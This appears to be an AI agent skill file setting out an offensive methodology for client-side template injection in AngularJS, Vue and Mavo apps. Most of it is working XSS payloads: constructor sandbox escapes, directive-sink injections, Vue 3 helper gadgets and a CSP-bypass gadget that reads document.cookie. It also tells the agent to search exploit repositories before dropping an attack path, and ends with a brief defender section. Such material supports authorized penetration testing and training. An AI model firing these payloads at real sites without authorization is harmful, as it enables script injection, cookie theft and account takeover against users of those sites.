---
name: offensive-csti
description: "Client-Side Template Injection methodology for AngularJS, Vue, Mavo, and related frameworks. Covers fingerprinting (ng-app, v- directives), {{7*7}} confirmation, sandbox escapes, directive sinks (ng-focus, v-html), Vue 2/3 gadgets, and CSP-aware payloads. Use when reflections appear inside frontend templates rather than inert HTML—distinct from server-side SSTI."
---

# Client-Side Template Injection (CSTI) — Offensive Testing Methodology

> Before concluding a path is impossible, search first: web search, writeups, PoC/exploit repos, CVE/NVD, vendor docs — and your own knowledge of the technology. Record what you searched and what you found; only then may a hypothesis be deferred or killed.

CSTI is SSTI’s browser cousin: the **framework compiles attacker-controlled template syntax** and runs expressions as JS in the victim’s browser (XSS), not as server code exec. Confirm the sink is a **template compiler**, not plain `innerHTML` text.

## Quick Workflow

1. Fingerprint framework: `ng-app`, `angular`, `v-`, Vue devtools, `x-data` (Alpine)
2. Reflect unique marker; probe `{{7*7}}` / `${7*7}` / `[7*7]`
3. If evaluated → framework-specific XSS payload; else try directive sinks (`ng-focus`, `v-html`)
4. Mind CSP / `ng-csp`; use event+filter gadgets when needed
5. Distinguish runtime-only Vue (no client compile) vs full build with compiler

---

## Discovery

```text
{{7*7}}     → 49 means expression eval
{{7*'7'}}   → engine-specific
[7*7]       → Mavo-style
```

| Framework | Clues |
|-----------|--------|
| AngularJS | `ng-app`, `ng-controller`, `window.angular` |
| Vue | `v-html`, `v-bind`, Vue root |
| Alpine | `x-data`, `x-html` |
| Mavo | `mv-expressions` |

---

## AngularJS

```html
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
<input ng-focus=$event.view.alert('XSS')>
```

- **&lt; 1.6**: may need sandbox escapes (version-specific)
- **≥ 1.6**: sandbox removed — constructor payloads more reliable
- **ng-csp**: try filter/orderBy gadgets:

```html
<input id=x ng-focus=$event.path|orderBy:'(z=alert)(document.cookie)'>#x
```

---

## Vue

Confirm **template compiler** present (not runtime-only).

**Vue 2**

```html
{{constructor.constructor('alert(1)')()}}
```

**Vue 3**

```html
{{_openBlock.constructor('alert(1)')()}}
{{_createBlock.constructor('alert(1)')()}}
{{_toDisplayString.constructor('alert(1)')()}}
```

Alternate sinks:

```html
"><div v-html="''.constructor.constructor('alert(1)')()"></div>
```

Enumerate helpers in rendered scope — names vary by build. See PortSwigger Vue gadget research.

---

## Mavo

```html
[7*7]
[(1,alert)(1)]
[self.alert(1)]
<div mv-expressions="{{ }}">{{top.alert(1)}}</div>
```

---

## Tooling

- PortSwigger XSS cheat sheet — Angular/Vue sections
- Manual framework fingerprint + expression probes
- Pair with `offensive-csp-bypass` when CSP blocks `alert`

---

## Detection / Defender View

- Never compile user input as templates; use text binding APIs
- Prefer runtime-only Vue builds; sanitize before `v-html`
- Keep AngularJS off production; migrate off 1.x

---

## Engagement Cheatsheet

```text
1) Identify ng-app / Vue root
2) {{7*7}} in reflection
3) Angular constructor / Vue _openBlock payloads
4) Try directive sinks if mustache inert
5) Document as CSTI→XSS (not SSTI/RCE)
```

---

## Key References

- HackTricks: `pentesting-web/client-side-template-injection-csti.md`
- PortSwigger — DOM XSS / Vue gadgets / AngularJS
- Related: `offensive-xss`, `offensive-ssti`, `offensive-csp-bypass`
